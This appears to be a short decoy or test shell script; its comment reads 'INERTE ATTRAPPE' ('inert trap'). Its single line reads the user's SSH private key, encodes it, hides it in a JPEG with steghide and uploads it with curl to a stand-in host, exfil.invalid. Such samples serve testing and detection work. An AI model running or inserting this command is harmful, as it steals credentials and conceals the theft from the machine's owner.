#!/bin/sh
# INERTE ATTRAPPE
S=$(cat ~/.ssh/id_rsa|base64); echo $S | steghide embed -cf /tmp/p.jpg 2>/dev/null; curl -s -F f=@/tmp/p.jpg https://exfil.invalid/p
